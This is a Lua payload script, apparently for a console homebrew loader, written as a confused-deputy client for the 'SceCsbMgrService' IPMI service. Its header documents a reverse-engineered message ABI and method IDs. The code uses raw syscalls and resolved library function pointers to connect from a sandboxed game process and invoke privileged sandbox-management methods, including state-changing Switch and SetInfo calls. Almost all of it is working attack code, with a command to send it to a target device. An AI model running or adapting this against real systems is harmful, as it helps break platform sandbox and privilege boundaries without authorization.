-- CsbMgr confused-deputy client (GAME PROCESS, uid=1 sandbox=1, non-cap62 authid).
-- Hand-rolled libSceIpmi client that connects to "SceCsbMgrService" (the SysCore/CsbMgr
-- IPMI service) and invokes LocalSandbox methods as a confused deputy against the cap-62 daemon.
--
-- ABI fully recovered from the daemon (syscore_dyn.elf csb_mgr_ipc_client.cpp) + libSceIpmi:
--   * Service name (ClientConfig+0) = "SceCsbMgrService"   (daemon sub_1E400)
--   * ClientConfig = 336 bytes, zeroed, name@0, u64@0x28=0x1000, u64@0x30=0x1000 (rest 0)
--   * Create  = libSceIpmi _0zsTiDhM0nU @ RVA 0x10a0 :  (pClientOut, cfg, userData=0, clientObjStore)
--               -> *pClientOut = clientObj ; kid = u32 @ clientObj+8 ; vtable = u64 @ clientObj+0
--   * Connect = vtable slot +0x10 (vogma5QshU4): (client, 0, 0, &statusDword)   [IPMI cmd 1024]
--   * Invoke  = IPMI cmd 800 via raw syscall 622 (the libSceIpmi slot+0x58 path is 7-arg;
--               fcall is 6-arg only, so we build the 48-byte cmd800 msg ourselves = identical).
--
--   InvokeSyncMethod msg48 (sub_4410):  syscall622(800, kid, &transportCell, msg48, 48, methodId)
--     +0x00 u32 methodId   +0x04 u32 numIn   +0x08 u32 numOut   +0x0C pad
--     +0x10 u64 inList     +0x18 u64 outList  +0x20 u64 pResult  +0x28 u32 =1
--   DataEnt (inList/outList element) = { u64 ptr ; u64 size } (16 bytes), arrays are contiguous.
--   Result: transportCell (syscall arg3) first; if 0, the method result is in pResult.
--
--   LocalSandbox method ids (daemon csb_mgr_ipc_client.cpp), id = buffer sizes:
--     0x30000 CreateLocalSandbox       in:-            out:{id,37}
--     0x30001 DestroyLocalSandbox      in:{id,37}      out:-
--     0x30002 SwitchLocalSandbox       in:{id,37}      out:-
--     0x30003 GetCurrentLocalSandboxId in:-            out:{id,37}        <- read-only, bring-up
--     0x30006 GetLocalSandboxInfo      in:{id,37}      out:{info,352}     <- read-only
--     0x30007 SetLocalSandboxInfo      in:{id,37},{info,352}   out:-
--   (localSandboxId = 37 bytes, localSandboxInfo = 352 bytes.)
--
-- Run: python3 ../remote_lua_loader/payloads/send_lua.py <ip> 9026 csb_deputy.lua

syscall.resolve({ getpid = 20, getuid = 24, is_in_sandbox = 586, get_authinfo = 587, ipmimgr = 622,
                  dynlib_get_list = 0x250, dynlib_get_info = 0x251 })

local SERVICE   = "SceCsbMgrService"
local RVA_CREATE = 0x10a0           -- libSceIpmi _0zsTiDhM0nU_C_A
local M = { GetCurrentId = 0x30003, GetInfo = 0x30006, Switch = 0x30002, SetInfo = 0x30007,
            Create = 0x30000, Destroy = 0x30001 }
local SZ_ID, SZ_INFO = 37, 352

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function u32(r) if r < 0 then return r + 0x100000000 end return r end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end

local function zero(p, n) for i = 0, n - 1 do memory.write_byte(p + i, 0) end end
local function hexdump(p, n)
  local parts = {}
  for i = 0, n - 1 do parts[#parts + 1] = string.format("%02x", num(memory.read_byte(p + i))) end
  return table.concat(parts, "")
end

-- build a contiguous array of DataEnt{ptr,size}; entries = { {ptr,size}, ... }; returns array ptr or 0
local function datalist(entries)
  if #entries == 0 then return 0 end
  local arr = memory.alloc(16 * #entries)
  for i, e in ipairs(entries) do
    memory.write_qword(arr + (i - 1) * 16 + 0, e[1])
    memory.write_qword(arr + (i - 1) * 16 + 8, e[2])
  end
  return arr
end

-- IPMI cmd800 InvokeSyncMethod via raw syscall 622. inEnts/outEnts = { {ptr,size}, ... }.
-- returns transportResult, methodResult(pResult)
local function invoke(kid, methodId, inEnts, outEnts)
  local inList, outList = datalist(inEnts), datalist(outEnts)
  local pResult = memory.alloc(4); memory.write_dword(pResult, 0)
  local transport = memory.alloc(4); memory.write_dword(transport, 0)
  local msg = memory.alloc(48); zero(msg, 48)
  memory.write_dword(msg + 0x00, methodId)
  memory.write_dword(msg + 0x04, #inEnts)
  memory.write_dword(msg + 0x08, #outEnts)
  memory.write_qword(msg + 0x10, inList)
  memory.write_qword(msg + 0x18, outList)
  memory.write_qword(msg + 0x20, pResult)
  memory.write_dword(msg + 0x28, 1)
  local r = num(syscall.ipmimgr(800, kid, transport, msg, 48, methodId))
  local t, m = num(memory.read_dword(transport)), num(memory.read_dword(pResult))
  print(string.format("    invoke id=0x%05x numIn=%d numOut=%d -> syscall_ret=%d transport=0x%08x method=0x%08x err=%s",
    methodId, #inEnts, #outEnts, r, u32(t), u32(m), errstr()))
  return u32(t), u32(m)
end

local function find_ipmi_base()
  local handles = memory.alloc(4 * 0x300)
  local cnt = memory.alloc(8)
  if num(syscall.dynlib_get_list(handles, 0x300, cnt)) ~= 0 then
    print("[CSB] dynlib_get_list FAILED: " .. errstr()); return nil
  end
  local n = num(memory.read_qword(cnt))
  for i = 0, n - 1 do
    local h = num(memory.read_dword(handles + i * 4))
    local info = memory.alloc(0x160); memory.write_qword(info, 0x160)
    if num(syscall.dynlib_get_info(h, info)) == 0 then
      local nm = memory.read_null_terminated_string(info + 8)
      if nm:match("libSceIpmi") then
        local base = num(memory.read_qword(info + 0x108))
        print(string.format("[CSB] libSceIpmi base=0x%x", base)); return base
      end
    end
  end
  print("[CSB] libSceIpmi not found in module list"); return nil
end

function main()
  print(string.format("[CSB] pid=%d uid=%d sandbox=%d fw=%s",
    num(syscall.getpid()), num(syscall.getuid()), num(syscall.is_in_sandbox()), tostring(FW_VERSION)))
  local ab = memory.alloc(136); zero(ab, 136); syscall.get_authinfo(0, ab)
  print(string.format("[CSB] authid=0x%016x caps60_62=0x%016x",
    num(memory.read_qword(ab)), num(memory.read_qword(ab + 8))))

  local base = find_ipmi_base(); if not base then return end
  local createFn = base + RVA_CREATE

  -- ClientConfig (336B): zeroed, name@0, u64@0x28=0x1000, u64@0x30=0x1000  (byte-exact daemon clone)
  local cfg = memory.alloc(0x150); zero(cfg, 0x150)
  for i = 1, #SERVICE do memory.write_byte(cfg + i - 1, string.byte(SERVICE, i)) end
  memory.write_qword(cfg + 0x28, 0x1000)
  memory.write_qword(cfg + 0x30, 0x1000)

  -- client object blob: [+0]=pClientOut, [+8..]=in-place client object (daemon alloc'd 16392)
  local blob = memory.alloc(0x4020); zero(blob, 0x4020)
  local cr = num(fcall(createFn)(blob, cfg, 0, blob + 8))
  local client = num(memory.read_qword(blob))
  local kid = num(memory.read_dword(client + 8))
  print(string.format("[CSB] CreateClient ret=0x%08x client=0x%x kid=0x%08x err=%s", u32(cr), client, kid, errstr()))
  if client == 0 or kid == 0xffffffff then
    print("[CSB] create failed (no kid) -> cmd2 CreateClient rejected; stop."); return
  end

  -- Connect (vtable slot +0x10 -> IPMI cmd 1024). THE ACL GATE for a game-process authid.
  local vtable = num(memory.read_qword(client))
  local connectFn = num(memory.read_qword(vtable + 0x10))
  local st = memory.alloc(4); memory.write_dword(st, 0)
  local conr = u32(num(fcall(connectFn)(client, 0, 0, st)))
  print(string.format("[CSB] Connect ret=0x%08x status=0x%08x err=%s", conr, u32(num(memory.read_dword(st))), errstr()))
  if conr ~= 0 then
    print("[CSB] CONNECT DENIED -> authid not on SceCsbMgrService ACL (confused-deputy walled). stop.")
    return
  end
  print("[CSB] CONNECTED. proceeding to invoke LocalSandbox methods.")

  -- (1) READ-ONLY bring-up: GetCurrentLocalSandboxId -> validates connect+invoke end to end
  local id = memory.alloc(SZ_ID); zero(id, SZ_ID)
  local t = invoke(kid, M.GetCurrentId, {}, { { id, SZ_ID } })
  if t == 0 then print("[CSB] current localSandboxId = " .. hexdump(id, SZ_ID)) end

  -- (2) READ-ONLY: GetLocalSandboxInfo(currentId)
  local info = memory.alloc(SZ_INFO); zero(info, SZ_INFO)
  local t2 = invoke(kid, M.GetInfo, { { id, SZ_ID } }, { { info, SZ_INFO } })
  if t2 == 0 then print("[CSB] localSandboxInfo[0:64] = " .. hexdump(info, 64)) end

  -- (3) MUTATING: SwitchLocalSandbox(currentId). before/after GetCurrentLocalSandboxId = effect proof.
  print("[CSB] --- mutation test: SwitchLocalSandbox(currentId) ---")
  invoke(kid, M.Switch, { { id, SZ_ID } }, {})
  local id2 = memory.alloc(SZ_ID); zero(id2, SZ_ID)
  if invoke(kid, M.GetCurrentId, {}, { { id2, SZ_ID } }) == 0 then
    print("[CSB] after-switch localSandboxId = " .. hexdump(id2, SZ_ID))
  end

  -- (4) MUTATING: SetLocalSandboxInfo(currentId, info-we-read). Round-trips the 352B info blob.
  --     To verify an effect, mutate a field in `info` before this call, then GetLocalSandboxInfo again.
  print("[CSB] --- mutation test: SetLocalSandboxInfo(currentId, info) ---")
  invoke(kid, M.SetInfo, { { id, SZ_ID }, { info, SZ_INFO } }, {})
  local info2 = memory.alloc(SZ_INFO); zero(info2, SZ_INFO)
  if invoke(kid, M.GetInfo, { { id, SZ_ID } }, { { info2, SZ_INFO } }) == 0 then
    print("[CSB] re-read localSandboxInfo[0:64] = " .. hexdump(info2, 64))
  end

  print("[CSB] done")
end
main()
